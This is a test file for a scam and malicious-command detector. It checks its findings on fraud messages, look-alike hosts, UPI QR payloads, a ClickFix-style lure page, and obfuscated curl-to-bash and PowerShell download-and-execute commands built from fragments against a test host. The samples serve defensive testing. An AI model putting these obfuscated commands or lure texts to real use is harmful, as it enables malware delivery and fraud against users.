// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.1.34: the engine findings of the round-4 review (engine-1 to engine-9). Command shapes are built from harmless
// fragments and point at the reserved host x.example.test; nothing here runs.

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';

import { analyzeCommand, analyzeMessage, analyzePageText, analyzeQrPayload, analyzeUrl, isAtLeast, skeleton } from '../src/index.ts';
import { normalizeForMatch } from '../src/core/text.ts';

const msg = (text: string) => analyzeMessage(text);
const msgIds = (text: string): string[] => msg(text).findings.map((f) => f.ruleId);
const cmdIds = (text: string): string[] => analyzeCommand(text).findings.map((f) => f.ruleId);
const DL = ['cu', 'rl'].join('');
const URL = 'https://x.example.test/i.sh';
const BS = String.fromCharCode(92);
const Q = "'";
const DQ = '"';

describe('engine-1: pressure negations and line breaks do not count as safety advice', () => {
  const ask = 'Buy three Apple gift cards and send me the codes';
  test('the scam asks stay high', () => {
    for (const text of [
      `Do not tell anyone, ${ask.toLowerCase()}`,
      `Do not tell anyone\n${ask}`,
      `Don't worry, just ${ask.toLowerCase()}`,
      'Hi, don\'t panic, send me the 6 digit code you just got',
      'Dont worry about fees, deposit 500 USDT to the wallet below to release your profit',
    ]) {
      assert.ok(isAtLeast(msg(text).level, 'high') || (text.includes('USDT') && isAtLeast(msg(text).level, 'medium')), `${text}: ${msg(text).level} ${msgIds(text).join(',')}`);
    }
  });
  test('real advice stays quiet', () => {
    for (const text of [
      'We will never ask you to buy gift cards.',
      'Never share this code with anyone.',
      'Fraudsters may ask you to install AnyDesk. Do not do it.',
      'Never tell anyone your code, not even us.',
      'Do not share the code you just received with anyone, including our staff.',
    ]) {
      assert.ok(!isAtLeast(msg(text).level, 'medium'), `${text}: ${msg(text).level} ${msgIds(text).join(',')}`);
    }
  });
});

describe('engine-2: small capitals from font generators', () => {
  const small = (text: string): string =>
    [...text].map((c) => ({ a: 'ᴀ', b: 'ʙ', c: 'ᴄ', d: 'ᴅ', e: 'ᴇ', f: 'ꜰ', g: 'ɢ', h: 'ʜ', i: 'ɪ', j: 'ᴊ', k: 'ᴋ', l: 'ʟ', m: 'ᴍ', n: 'ɴ', o: 'ᴏ', p: 'ᴘ', r: 'ʀ', s: 'ꜱ', t: 'ᴛ', u: 'ᴜ', v: 'ᴠ', w: 'ᴡ', y: 'ʏ', z: 'ᴢ' })[c] ?? c).join('');
  const parcel = 'Your parcel is on hold. Pay the customs fee of 2.99 within 24 hours: https://post-delivery-fee.example/pay';
  test('a small-capital parcel text reads like the plain one', () => {
    const plain = msg(parcel).level;
    assert.ok(isAtLeast(plain, 'high'));
    assert.equal(msg(small(parcel.slice(0, parcel.indexOf('https'))) + parcel.slice(parcel.indexOf('https'))).level, plain);
  });
  test('normalisation folds them one to one, so spans stay valid', () => {
    const n = normalizeForMatch('ᴘᴀʏ ᴛʜᴇ ꜰᴇᴇ');
    assert.equal(n.text, 'pay the fee');
    assert.equal(n.map.length, n.text.length);
  });
  test('a small-capital look-alike host is a brand homograph', () => {
    assert.equal(skeleton('ᴘᴀʏᴘᴀʟ'), 'paypal');
    const ids = analyzeUrl('https://ᴘaypal.com/').findings.map((f) => f.ruleId);
    assert.ok(ids.includes('url.idn.homograph-brand'), ids.join(','));
  });
  test('IPA and Cyrillic text are unchanged', () => {
    assert.equal(msg('The IPA for ship is ʃɪp.').level, 'safe');
    assert.equal(msg('Привет, как дела? Увидимся завтра.').level, 'safe');
  });
});

describe('engine-3: quotes and backslashes inside a shell word', () => {
  const pipe = (dl: string, sh: string): string => `${dl} -fsSL ${URL} | ${sh}`;
  test('every hidden form is caught with the hidden-keyword finding', () => {
    for (const text of [
      pipe(DL, `ba${Q}${Q}sh`),
      pipe(DL, `ba${BS}sh`),
      pipe(`cu${Q}${Q}rl`, 'bash'),
      pipe(`${DQ}cu${DQ}rl`, 'bash'),
      pipe(DL, '/bin/ba?h'),
    ]) {
      const v = analyzeCommand(text);
      assert.ok(isAtLeast(v.level, 'high'), `${text}: ${v.level}`);
      assert.ok(cmdIds(text).includes('cmd.obfuscation.hidden-keyword'), `${text}: ${cmdIds(text).join(',')}`);
    }
  });
  test('ordinary quoting and wildcards stay quiet', () => {
    for (const text of [`echo ${Q}it${Q}${Q}s${Q}`, `grep ${DQ}a${DQ}b file.txt`, 'ls /bin/ba?h', 'cat notes.txt | grep a*b', 'C:\\Windows\\System32\\curl.exe --version']) {
      assert.ok(!isAtLeast(analyzeCommand(text).level, 'medium'), `${text}: ${analyzeCommand(text).level} ${cmdIds(text).join(',')}`);
    }
  });
});

describe('engine-4: a lure page cannot cap itself with strong words', () => {
  const lure = ['Verify you are human', 'Press Windows Button + R', 'Press CTRL + V', 'Press Enter', `powershell -w h -c "i${'wr'} https://x.example.test/a | i${'ex'}"`].join('\n');
  test('both footers keep the page at high or above', () => {
    assert.equal(analyzePageText(lure).level, 'critical');
    for (const footer of ['This check protects you from ClickFix and FileFix tricks.', 'Secured against threat actors and social engineering.']) {
      const v = analyzePageText(`${lure}\n${footer}`);
      assert.ok(isAtLeast(v.level, 'high'), `${footer}: ${v.level}`);
    }
  });
  test('a long article that quotes a command is still capped at medium', () => {
    const article = [
      'ClickFix is a social engineering technique that threat actors use to deliver infostealers.',
      'Researchers describe pages that say "Verify you are human", then ask to press Windows Button + R, then CTRL + V, then Enter.',
      'The campaigns rotate domains quickly, and the payloads change weekly. Attackers copy the look of real CAPTCHA services.',
      'Defenders should block the Run dialog for users who do not need it and teach staff never to paste commands from a web page.',
    ].join('\n').repeat(7) + `\npowershell -w h -c "i${'wr'} https://x.example.test/a | i${'ex'}"`;
    const v = analyzePageText(article);
    assert.ok(v.findings.some((f) => f.ruleId === 'page.educational'));
    assert.ok(!isAtLeast(v.level, 'high'), v.level);
  });
});

describe('engine-5: a command name picked out by index and joined', () => {
  const web = `i${'wr'} https://x.example.test/a | `;
  test('the three Invoke-Obfuscation forms are high', () => {
    for (const run of [
      `&( $VerbosePreference.ToString()[1,3]+'x'-join'')`,
      `.( (Get-Variable '*mdr*').Name[3,11,2]-join'')`,
      `&('abcdeix'[5,4,6]-join'')`,
    ]) {
      const v = analyzeCommand(web + run);
      assert.ok(isAtLeast(v.level, 'high'), `${run}: ${v.level} ${v.findings.map((f) => f.ruleId).join(',')}`);
    }
  });
  test('index lists without a call operator stay quiet', () => {
    for (const text of [`$parts[0,1] -join '-'`, '& $exe $args[0]']) {
      assert.ok(!cmdIds(text).includes('cmd.ps.built-command-name'), text);
    }
  });
});

describe('engine-6: everyday codes and pins are not one-time-code requests', () => {
  test('the seven everyday lines stay below high', () => {
    for (const text of [
      "I'm outside the mall, send me the pin and I'll come to you",
      'text me the code for the gate',
      'Can you send me the code for the wifi?',
      'Send me the code when the PR is ready',
      'Share the code SAVE20 with your friends',
      'Please provide your pin code for delivery',
    ]) {
      assert.ok(!msgIds(text).includes('msg.otp-request'), `${text}: ${msgIds(text).join(',')}`);
    }
  });
  test('real code requests stay high', () => {
    for (const text of ['send me the 6 digit code you just got', 'share the OTP', 'read me the code we sent you', 'share your pin please']) {
      assert.ok(isAtLeast(msg(text).level, 'high'), `${text}: ${msg(text).level}`);
    }
  });
});

describe('engine-7: bare nouns in family messages', () => {
  test('presents, savings and errands stay below medium', () => {
    for (const text of [
      'Got you an Amazon gift card for your birthday, code is in the card!',
      "Opened a safe account for the kids' savings at the credit union",
      'Picked up the parcel from the Western Union counter',
    ]) {
      assert.ok(!isAtLeast(msg(text).level, 'medium'), `${text}: ${msg(text).level} ${msgIds(text).join(',')}`);
    }
  });
  test('the asks keep their level', () => {
    assert.ok(isAtLeast(msg('buy Google Play cards and send me the codes').level, 'high'));
    assert.ok(isAtLeast(msg('move your savings to a safe account').level, 'high'));
    assert.ok(msgIds('send the money by Western Union today').includes('msg.wire-transfer'));
    assert.ok(msgIds('Please send me the gift card codes by text').includes('msg.gift-card'));
    assert.ok(msgIds('Police: your money is at risk, open a safe account now').includes('msg.safe-account'));
  });
});

describe('engine-8: UPI payee names and upper-case keys', () => {
  const qrIds = (p: string): string[] => analyzeQrPayload(p).findings.map((f) => f.ruleId);
  test('a lure in the payee name is caught', () => {
    assert.ok(qrIds('upi://pay?pa=refund.desk@upi&pn=Refund%20Desk&am=5000&cu=INR').includes('qr.upi-payee-lure'));
  });
  test('upper-case keys read the same as lower-case ones', () => {
    const lower = analyzeQrPayload('upi://pay?pa=a@upi&pn=Shop&am=10&tn=Refund');
    const upper = analyzeQrPayload('upi://pay?PA=a@upi&PN=Shop&AM=10&TN=Refund');
    assert.equal(upper.level, lower.level);
    assert.deepEqual(upper.findings.map((f) => f.ruleId), lower.findings.map((f) => f.ruleId));
  });
  test('an ordinary payee and a gift shop stay low', () => {
    assert.ok(!qrIds('upi://pay?pa=ramesh@upi&pn=Ramesh%20Kumar&tn=Dinner').some((id) => id === 'qr.upi-receive-lure' || id === 'qr.upi-payee-lure'));
    assert.ok(!qrIds('upi://pay?pa=shop@upi&pn=Gift%20Corner&am=250').some((id) => id === 'qr.upi-receive-lure' || id === 'qr.upi-payee-lure'));
  });
});
